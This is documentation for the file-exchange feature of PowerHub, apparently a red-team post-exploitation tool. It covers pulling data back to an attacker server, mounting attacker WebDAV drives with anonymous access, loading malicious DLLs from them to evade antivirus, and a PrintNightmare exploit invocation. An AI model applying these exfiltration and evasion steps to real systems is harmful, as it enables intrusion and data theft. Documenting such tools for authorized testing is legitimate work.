# File Exchange

The file exchange offers a way to transfer files via HTTP back to the host.
Think [Droopy](https://github.com/stackp/Droopy).

This feature can also be used on the command line with `PushTo-Hub`. It can transfer files or data from stdin via HTTP back to the PowerHub server.

If you have the necessary Python modules installed, a WebDAV service is also
started. You can mount it on the target as two network drives with
`Mount-WebDAV` or `mwd` (as `S:` and `R:` by default). Be careful, it allows anonmyous access.

One drive is read-only -- maybe you can bypass a weak anti virus with this. Some exploits require a DLL, for example, so the idea is that you mount the  WebDAV drive, put malicious DLLs in the read-only directory, and then load them like this, for example:

```powershell
PS C:\> Import-Module .\cve-2021-1675.ps1
PS C:\> Invoke-Nightmare -DLL "R:\evil-exploit-code.dll"
```

The other has two folders and is writeable by everyone:

* `public` with read/write access for everyone
* `blackhole` for dropping sensitive data. Any file placed here via WebDAV
  will immediately be moved to the `upload` directory on the attacker machine.
